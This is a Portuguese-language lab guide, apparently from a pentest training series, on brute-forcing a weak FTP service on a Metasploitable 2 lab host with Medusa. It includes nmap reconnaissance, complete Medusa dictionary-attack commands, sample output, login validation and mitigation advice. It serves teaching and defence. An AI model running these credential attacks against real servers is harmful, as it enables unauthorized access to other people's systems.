# 02 — Cenário 1: Força Bruta em FTP com Medusa

## 1. Objetivo

Demonstrar como um serviço **FTP** (*File Transfer Protocol*) configurado sem limitação de tentativas e com credenciais fracas fica exposto a ataques de dicionário/força bruta automatizados utilizando o **Medusa**.

> **Contexto técnico:** O FTP clássico (porta `21/tcp`) transmite usuário e senha **em texto claro**, além de não oferecer autenticação multifator ou proteção nativa contra múltiplas tentativas consecutivas.

---

## 2. Reconhecimento do Serviço

Antes do teste de credenciais, confirme que o serviço FTP está ativo e identifique sua versão:

```bash
nmap -sV -p 21 192.168.56.102
```

Também é possível testar se o acesso anônimo (`anonymous`) está permitido:

```bash
nmap --script ftp-anon -p 21 192.168.56.102
```

---

## 3. Execução Controlada com Medusa

### Entendendo os parâmetros

| Flag | Significado |
| --- | --- |
| `-h` | Endereço IP ou hostname do alvo (no laboratório: `192.168.56.102`). |
| `-U` | Arquivo de *wordlist* contendo nomes de usuário. |
| `-u` | Nome de usuário único (alternativa a `-U`). |
| `-P` | Arquivo de *wordlist* contendo senhas. |
| `-p` | Senha única (alternativa a `-P`). |
| `-M ftp` | Módulo de protocolo a ser utilizado (`ftp`). |
| `-t 4` | Número de conexões paralelas (*threads*). |
| `-f` | Interrompe a busca para um usuário assim que uma senha válida é encontrada. |
| `-O arquivo` | (Opcional) Salva o log da saída em arquivo local. |

### Comando 1 — Lista de usuários e lista de senhas

```bash
medusa -h 192.168.56.102 \
  -U wordlists/usuarios.txt \
  -P wordlists/senhas-comuns.txt \
  -M ftp \
  -t 4 \
  -f
```

### Comando 2 — Usuário específico (mais rápido e focado)

```bash
medusa -h 192.168.56.102 \
  -u msfadmin \
  -P wordlists/senhas-comuns.txt \
  -M ftp \
  -t 4 \
  -F
```

> `-F` (maiúsculo) interrompe toda a execução assim que a primeira credencial válida é encontrada em qualquer usuário.

### Exemplo ilustrativo do formato de saída esperado

> *Nota: o trecho abaixo é apenas um exemplo ilustrativo do formato exibido pelo Medusa quando encontra uma credencial válida, para referência durante a leitura do terminal.*

```text
Medusa v2.x [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks
ACCOUNT CHECK: [ftp] Host: 192.168.56.102 (1 of 1) User: msfadmin (1 of 1)
ACCOUNT FOUND: [ftp] Host: 192.168.56.102 User: msfadmin Password: <SENHA_ENCONTRADA> [SUCCESS]
```

---

## 4. Validação Controlada do Acesso

Após o Medusa reportar `[SUCCESS]`, valide manualmente se não se trata de falso positivo conectando ao servidor FTP (sem modificar arquivos):

```bash
ftp 192.168.56.102
```

Comandos básicos seguros para validação pós-login:

```text
ftp> ls
ftp> pwd
ftp> bye
```

---

## 5. Impacto e Riscos Identificados

- **Credenciais em texto claro:** qualquer interceptação na rede (*sniffing*) expõe usuário, senha e arquivos transferidos.
- **Ausência de *rate limiting*:** centenas de combinações podem ser testadas rapidamente sem bloqueio.
- **Exposição lateral:** contas FTP locais frequentemente compartilham credenciais com SSH ou Samba no mesmo servidor.
- **Serviço desatualizado:** no Metasploitable 2, o `vsftpd 2.3.4` é historicamente conhecido por possuir vulnerabilidade crítica adicional além de credenciais fracas.

---

## 6. Recomendações de Mitigação

1. **Substituir FTP por SFTP ou FTPS:** garante criptografia em trânsito para credenciais e dados.
2. **Desabilitar login anônimo** e remover contas não utilizadas.
3. **Aplicar *rate limiting* e bloqueio automático:** configurar **Fail2ban** monitorando logs do servidor (`vsftpd.log` ou `auth.log`).
4. **Exigir senhas fortes** e proibir reutilização entre serviços diferentes.
5. **Restringir o acesso por firewall** (`ufw` / `nftables`) apenas às sub-redes administrativas necessárias.
6. **Manter o software atualizado** e auditar versões instaladas periodicamente.
